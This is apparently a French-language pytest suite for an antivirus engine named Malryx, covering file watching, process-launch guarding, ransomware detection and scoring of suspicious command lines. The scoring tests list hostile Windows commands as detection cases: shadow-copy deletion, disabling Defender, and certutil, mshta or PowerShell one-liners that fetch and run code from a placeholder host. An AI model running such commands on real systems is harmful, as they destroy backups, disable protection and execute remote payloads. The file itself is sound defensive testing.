"""Protection en temps réel : ne rien oublier, ne pas s'attaquer aux programmes honnêtes, ne laisser aucun programme figé."""
import os
import subprocess
import sys
import threading
import time
import zipfile

import psutil
import pytest

from malryx import ransomware, winsys
from malryx.engine import MALWARE, OK
from malryx.execguard import ExecGuard, scripts, suspicious
from malryx.ransomware import RansomwareShield
from malryx.realtime import Pending, RealTimeProtection

BAD = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + b"EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"       # fichier de test standard, inoffensif


def wait_for(cond, seconds=8):
    end = time.time() + seconds
    while time.time() < end:
        if cond():
            return True
        time.sleep(0.05)
    return cond()


# ---------------------------------------------------------------- file d'attente et surveillance des dossiers
def test_un_fichier_modifie_dix_fois_est_analyse_une_fois():
    q = Pending(); q.CALM = 0.1
    for _ in range(10):
        q.put("/x/a.txt"); q.put("/x/b.txt")
    got = [q.get(1), q.get(1)]
    assert got == ["/x/a.txt", "/x/b.txt"] and q.get(0.2) is None


def test_un_fichier_en_cours_d_analyse_repasse_apres():
    """Modifié pendant son analyse : il doit être analysé à nouveau, mais pas deux fois en même temps."""
    q = Pending(); q.CALM = 0.05
    q.put("a"); assert q.get(1) == "a"
    q.put("a"); assert q.get(0.3) is None
    q.done("a"); assert q.get(1) == "a"


@pytest.fixture
def rtp(engine, settings, tmp_path, monkeypatch):
    monkeypatch.setattr(winsys, "risky_dirs", lambda: [tmp_path])
    monkeypatch.setattr(winsys, "startup_snapshot", dict)
    events = []
    r = RealTimeProtection(engine, settings, lambda k, d: events.append((k, d)))
    r.events = events
    yield r
    r.stop()


def test_rafale_de_fichiers(rtp, tmp_path):
    """300 fichiers décompressés d'un coup : chacun faisait attendre les suivants 0,4 s, le dernier était vu après 2 minutes."""
    rtp.settings.data["auto_quarantine"] = False
    assert rtp.start()
    for i in range(300):
        (tmp_path / f"f{i}.bat").write_text(f"echo {i}")
    (tmp_path / "zz.ps1").write_bytes(BAD)
    assert wait_for(lambda: any(k == "threat" for k, _ in rtp.events), 10)
    threat = next(d for k, d in rtp.events if k == "threat")
    assert threat["path"].endswith("zz.ps1") and threat["treated"] is False


def test_notifications_perdues(rtp, tmp_path, monkeypatch):
    """Des milliers de fichiers d'un coup : Windows jette les notifications en trop, et le virus passait inaperçu."""
    from watchdog.events import EventsLostEvent
    from malryx.realtime import _Handler
    unseen = tmp_path / "archive"; unseen.mkdir()
    monkeypatch.setattr(winsys, "risky_dirs", lambda: [tmp_path / "ailleurs"])
    (tmp_path / "ailleurs").mkdir()
    old = unseen / "ancien.ps1"; old.write_bytes(BAD.replace(b"X5O", b"X6O")); os.utime(old, (1e9, 1e9))
    assert rtp.start()
    (unseen / "sous").mkdir(); (unseen / "sous" / "virus.ps1").write_bytes(BAD)
    assert not wait_for(lambda: rtp.events[-1][0] == "threat", 1.5)
    _Handler(rtp.q.put, None, rtp._note_lost).dispatch(EventsLostEvent(str(unseen), is_directory=True))
    assert wait_for(lambda: any(k == "threat" for k, _ in rtp.events))


def test_date_remise_apres_modification(rtp, tmp_path):
    """Contenu remplacé, même taille, ancienne date remise : le verdict précédent était repris tel quel."""
    f = tmp_path / "outil.ps1"; f.write_bytes(b"#" * len(BAD)); os.utime(f, (1e9, 1e9))
    assert rtp.engine.scan_file(str(f))["verdict"] == OK
    assert rtp.start()
    f.write_bytes(BAD); os.utime(f, (1e9, 1e9))
    assert rtp.engine.scan_file(str(f))["verdict"] == MALWARE
    assert wait_for(lambda: any(k == "threat" for k, _ in rtp.events))


def test_dossier_deplace_puis_recree(rtp, tmp_path, monkeypatch):
    d = tmp_path / "Téléchargements"; d.mkdir()
    monkeypatch.setattr(winsys, "risky_dirs", lambda: [d])
    assert rtp.start()
    d.rename(tmp_path / "ancien"); d.mkdir()
    rtp._renew(rtp.stop_evt)
    (d / "virus.ps1").write_bytes(BAD)
    assert wait_for(lambda: any(k == "threat" for k, _ in rtp.events))
    assert len(rtp.watched) == len(rtp.observer.emitters) == 1


def test_ecrit_en_deux_fois(rtp, tmp_path):
    """Créé vide puis rempli moins de 3 secondes après : la seconde version n'était jamais analysée."""
    assert rtp.start()
    f = tmp_path / "facture.ps1"; f.write_text("rem")
    time.sleep(1.2)
    f.write_bytes(BAD)
    assert wait_for(lambda: any(k == "threat" for k, _ in rtp.events))
    assert not f.exists() and next(d for k, d in rtp.events if k == "threat")["treated"]


def test_dossier_nomme_comme_malryx(rtp, tmp_path):
    """Un dossier quelconque appelé « Malryx » ou « x.particulier » n'était pas surveillé."""
    for d in ("Malryx", "mes.particuliers"):
        (tmp_path / d).mkdir()
        assert rtp._wanted(str(tmp_path / d / "a.exe"))
    assert not rtp._wanted(str(tmp_path / "film.zip.part")) and not rtp._wanted(str(tmp_path / "~$devis.docx"))


def test_arret_puis_reprise(rtp):
    """Couper puis remettre la protection laissait tourner les anciens fils en plus des nouveaux."""
    def threads():
        return sum(t.name.startswith("rt") for t in threading.enumerate())
    assert rtp.start(); n = threads()
    for _ in range(3):
        rtp.stop(); rtp.start()
    assert wait_for(lambda: threads() <= n)


def test_un_dossier_refuse_n_empeche_pas_les_autres(rtp, tmp_path, monkeypatch):
    (tmp_path / "bon").mkdir()
    real = rtp._watch
    from watchdog.observers.api import BaseObserver
    schedule = BaseObserver.schedule

    def refuse(self, h, p, **kw):
        if p.endswith("refuse"):
            raise PermissionError("accès refusé")
        return schedule(self, h, p, **kw)
    monkeypatch.setattr(BaseObserver, "schedule", refuse)
    (tmp_path / "refuse").mkdir()
    monkeypatch.setattr(winsys, "risky_dirs", lambda: [tmp_path / "refuse", tmp_path / "bon"])
    assert rtp.start() and real and len(rtp.watched) == 1


# ---------------------------------------------------------------- lancement des programmes
def test_guillemets_de_la_ligne_de_commande(engine, settings, tmp_path):
    """« C:\\Mes documents\\x.ps1 » : sans les guillemets, le script lancé n'était pas retrouvé, donc pas analysé."""
    s = tmp_path / "mon script.ps1"; s.write_bytes(BAD)
    exe = tmp_path / "powershell.exe"; exe.write_bytes(b"x")
    g = ExecGuard(engine, settings, lambda *a: None)
    block, r = g.decide(str(exe), subprocess.list2cmdline(["powershell.exe", "-File", str(s)]))
    assert block and r["path"] == str(s)
    block, r = g.decide(str(exe), "powershell.exe -File \"mon script.ps1\"", cwd=str(tmp_path))
    assert block


def test_windows_temp_n_est_pas_de_confiance():
    from malryx.execguard import trusted_location
    assert trusted_location(r"C:\Windows\System32\notepad.exe") and trusted_location(r"C:\Program Files\X\x.exe")
    assert not trusted_location(r"C:\Windows\Temp\x.exe") and not trusted_location(r"C:\Users\a\x.exe")


@pytest.mark.skipif(sys.platform == "win32", reason="processus de test Linux")
def test_aucun_programme_ne_reste_fige(engine, settings, monkeypatch):
    """Erreur pendant l'analyse, ou Malryx fermé au même moment : le programme retenu doit repartir."""
    g = ExecGuard(engine, settings, lambda *a: None)
    g.my_pid = -1
    monkeypatch.setattr(g, "decide", lambda *a, **k: 1 / 0)
    p = subprocess.Popen(["sleep", "30"])
    try:
        g._handle_pid(p.pid)
        assert psutil.Process(p.pid).status() != psutil.STATUS_STOPPED and not g.held
        go = threading.Event()
        monkeypatch.setattr(g, "decide", lambda *a, **k: (go.wait(5), (False, {"verdict": OK}))[1])
        t = threading.Thread(target=g._handle_pid, args=(p.pid,)); t.start()
        assert wait_for(lambda: p.pid in g.held)        # et non l'état du programme : un autre Malryx ouvert peut le relancer
        g.stop()
        assert psutil.Process(p.pid).status() != psutil.STATUS_STOPPED
        go.set(); t.join()
    finally:
        p.kill(); p.wait()


# ---------------------------------------------------------------- anti-ransomware
@pytest.fixture
def docs(tmp_path, monkeypatch):
    d = tmp_path / "Documents"; d.mkdir()
    monkeypatch.setattr(winsys, "user_dirs", lambda *a, **k: [d])
    for i in range(20):
        with zipfile.ZipFile(d / f"rapport{i}.docx", "w") as z:
            z.writestr("a.xml", "bonjour " * 2000)
        (d / f"photo{i}.jpg").write_bytes(b"\xff\xd8\xff\xe0" + os.urandom(8000))
    return d


@pytest.fixture
def shield(settings, docs):
    alerts = []
    s = RansomwareShield(settings, lambda k, d: alerts.append(d))
    s.deploy(); s.armed_at = 0
    s._respond = alerts.append
    s.alerts = alerts
    return s


def test_usages_ordinaires_sans_alerte(shield, docs):
    """Retoucher des photos, décompresser, télécharger, coder ou renommer déclenchait l'alerte et figeait un programme innocent."""
    for i in range(60):
        for name, data in ((f"img{i}.cr2", os.urandom(8000)), (f"clip{i}.mp4", os.urandom(8000)), (f"part{i}.sav", os.urandom(8000)),
                           (f"code{i}.ts", b"const a = 1;" * 200), (f"arch{i}.zip", b"PK\3\4" + os.urandom(8000)),
                           (f"obj{i}.o", os.urandom(8000))):
            (docs / name).write_bytes(data)
            shield.on_event("created", str(docs / name)); shield.on_event("modified", str(docs / name))
    for i in range(20):         # enregistrement par Word, sauvegardes, renommages
        shield.on_event("moved", str(docs / f"~WRD{i}.tmp"), str(docs / f"rapport{i}.docx"))
        os.rename(docs / f"photo{i}.jpg", docs / f"vacances {i}.jpg")
        shield.on_event("moved", str(docs / f"photo{i}.jpg"), str(docs / f"vacances {i}.jpg"))
        shield.on_event("deleted", str(docs / f"arch{i}.zip"))
    assert not wait_for(lambda: shield.alerts, 0.3)


def test_documents_chiffres_sur_place(shield, docs):
    for i in range(10):
        (docs / f"rapport{i}.docx").write_bytes(os.urandom(9000)); shield.on_event("modified", str(docs / f"rapport{i}.docx"))
    assert wait_for(lambda: shield.alerts)


def test_seul_le_debut_est_chiffre(shield, docs):
    """Les ransomwares rapides ne chiffrent que les premiers Ko."""
    for i in range(10):
        f = docs / f"photo{i}.jpg"; f.write_bytes(os.urandom(4096) + b"\0" * 200000); shield.on_event("modified", str(f))
    assert wait_for(lambda: shield.alerts)


def test_renommes_avec_une_extension_inconnue(shield, docs):
    for i in range(10):
        a, b = docs / f"photo{i}.jpg", docs / f"photo{i}.jpg.locked"
        os.rename(a, b); shield.on_event("moved", str(a), str(b))
    assert wait_for(lambda: shield.alerts)


def test_appats(shield, docs):
    c = docs / ransomware.CANARY_NAMES[0]
    shield.on_event("modified", str(c)); assert not shield.alerts           # attributs modifiés, contenu intact
    c.unlink(); shield.on_event("deleted", str(c))
    assert not wait_for(lambda: shield.alerts, 0.3)                          # supprimé seul : un nettoyage, pas une attaque
    c = docs / ransomware.CANARY_NAMES[2]
    with open(c, "r+b") as f:               # réécrit sur place : Windows refuse de recréer un fichier caché
        f.write(os.urandom(4000))
    shield.on_event("modified", str(c))
    assert wait_for(lambda: shield.alerts)
    shield.deploy(); assert shield._intact(c)                               # l'appât abîmé est remis en état


def test_destruction_par_malryx_sans_alerte(shield, docs):
    from malryx import privacy
    files = [docs / f"rapport{i}.docx" for i in range(20)]
    seen = []
    real = os.fsync

    def spy(fd):
        real(fd); seen.append(1)
        for f in files:
            if f.exists():
                shield.on_event("modified", str(f)) if ransomware._is_ours(str(f)) else None
    os.fsync = spy
    try:
        n, err = privacy.shred([str(f) for f in files])
    finally:
        os.fsync = real
    assert n == 20 and not err and seen and not shield.alerts


@pytest.mark.skipif(sys.platform == "win32", reason="processus de test Linux")
def test_attaque_reelle_le_bon_programme_est_suspendu(engine, settings, docs, tmp_path, monkeypatch):
    """Un innocent écrit plus que l'attaquant : il est relancé, et c'est l'attaquant qui reste suspendu."""
    monkeypatch.setattr(winsys, "risky_dirs", lambda: [docs]); monkeypatch.setattr(winsys, "startup_snapshot", dict)
    monkeypatch.setattr(psutil.Process, "children", lambda *a, **k: [])         # lancés par le test, pas par Malryx
    events = []
    shield = RansomwareShield(settings, lambda k, d: events.append((k, d)))
    rtp = RealTimeProtection(engine, settings, lambda k, d: events.append((k, d)), ransomware=shield)
    innocent = subprocess.Popen([sys.executable, "-c", "import time\nf=open(%r,'wb')\nwhile 1:\n f.write(b'x'*3000000); f.flush(); f.seek(0); time.sleep(.02)"
                                 % str(tmp_path / "gros.bin")])
    attack = "import os,sys,time\nd=%r\nk=0\nwhile 1:\n for i in range(20):\n  p=os.path.join(d,f'rapport{i}.docx')\n  open(p,'wb').write(os.urandom(60000)); time.sleep(.1)\n  k+=1" % str(docs)
    try:
        assert rtp.start()
        shield.armed_at = 0
        bad = subprocess.Popen([sys.executable, "-c", attack])
        assert wait_for(lambda: any(k == "ransomware" for k, _ in events), 15)
        d = next(d for k, d in events if k == "ransomware")
        assert [s["pid"] for s in d["suspended"]] == [bad.pid], d
        assert psutil.Process(bad.pid).status() == psutil.STATUS_STOPPED
        assert psutil.Process(innocent.pid).status() != psutil.STATUS_STOPPED
        assert MALWARE
    finally:
        rtp.stop()
        for p in (innocent, bad):
            p.kill(); p.wait()


# ---------------------------------------------------------------- lignes de commande
def points(cmd):
    return sum(p for _, p in suspicious(cmd))


def test_commande_piegee():
    """« certutil -urlcache » répété sur toute la longueur permise figeait Malryx, protection comprise, pendant deux minutes."""
    for w in ("certutil -urlcache ", "powershell ", "powershell -e ", "netsh ", "\\run ", "reg add \\run \\appdata", "wmic shadowcopy ", " ", "a", '"', ".js"):
        cmd = (w * 32700)[:32700]
        t0 = time.perf_counter()
        suspicious(cmd); sum(1 for _ in scripts(cmd))
        assert time.perf_counter() - t0 < 1, w


@pytest.mark.parametrize("cmd", [
    "vssadmin.exe Delete Shadows /all /quiet", "wmic shadowcopy delete", 'wmic shadowcopy where "id=1" delete /nointeractive',
    "powershell -c Get-WmiObject Win32_Shadowcopy | ForEach-Object {$_.Delete();}", "bcdedit /set {default} recoveryenabled No",
    "wbadmin delete catalog -quiet", "powershell Set-MpPreference -DisableRealtimeMonitoring $true", "powershell Set-MpPreference -DisableRealtimeMonitoring:1",
    "powershell -Command Add-MpPreference -ExclusionPath C:\\", "certutil /urlcache /split /f http://x.example/a.exe a.exe",
    "certutil.exe -f -urlcache https://x.example/a.exe", "mshta.exe http://x.example/a.hta", '"C:\\Windows\\System32\\mshta.exe" "javascript:a()"',
    "regsvr32 /s /n /u /i:http://x.example/a.sct scrobj.dll", "wevtutil clear-log System", "netsh advfirewall set allprofiles state off",
    "powershell -w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://x.example')", "pwsh -nop -win 1 -c iwr http://x.example/a | iex"])
def test_commandes_d_attaque(cmd):
    assert points(cmd) >= 60


@pytest.mark.parametrize("cmd", [
    "vssadmin list shadows", "wmic shadowcopy list brief", "bcdedit /enum", "certutil -hashfile a.iso SHA256", "netsh wlan show profiles",
    "powershell -NoProfile -File C:\\Outils\\sauvegarde.ps1", "powershell Get-MpPreference", "reg add HKCU\\Software\\X /v run /d 1", "wevtutil qe System /c:5",
    "schtasks /create /tn Sauvegarde /tr C:\\Outils\\s.exe /sc daily", "msiexec /i https://x.example/a.msi", "powershell iwr https://x.example/a.zip -OutFile a.zip",
    "C:\\Program Files\\Certutils\\app.exe --decode x"])
def test_commandes_normales(cmd):
    assert points(cmd) < 60


def test_script_nomme_dans_une_commande():
    """« cmd /c ""C:\\Mes documents\\x.bat" " » (double-clic dans l'Explorateur), ou un chemin entre apostrophes dans PowerShell."""
    for cmd, name in (('cmd.exe /c ""C:\\Mes documents\\x.bat" "', "C:\\Mes documents\\x.bat"), ("wscript C:\\a.vbs //B", "C:\\a.vbs"),
                      ('powershell -Command "& \'C:\\Mes documents\\x.ps1\' -a 1"', "C:\\Mes documents\\x.ps1"),
                      ('powershell -c "cd C:\\; .\\x.ps1"', ".\\x.ps1"), ('mshta "C:\\x.hta"', "C:\\x.hta"), ("cscript x.JS", "x.JS")):
        assert name in list(scripts(cmd)), cmd
    assert not list(scripts("notepad C:\\lettre.txt")) and len(list(scripts("a.js " * 5000))) <= 200
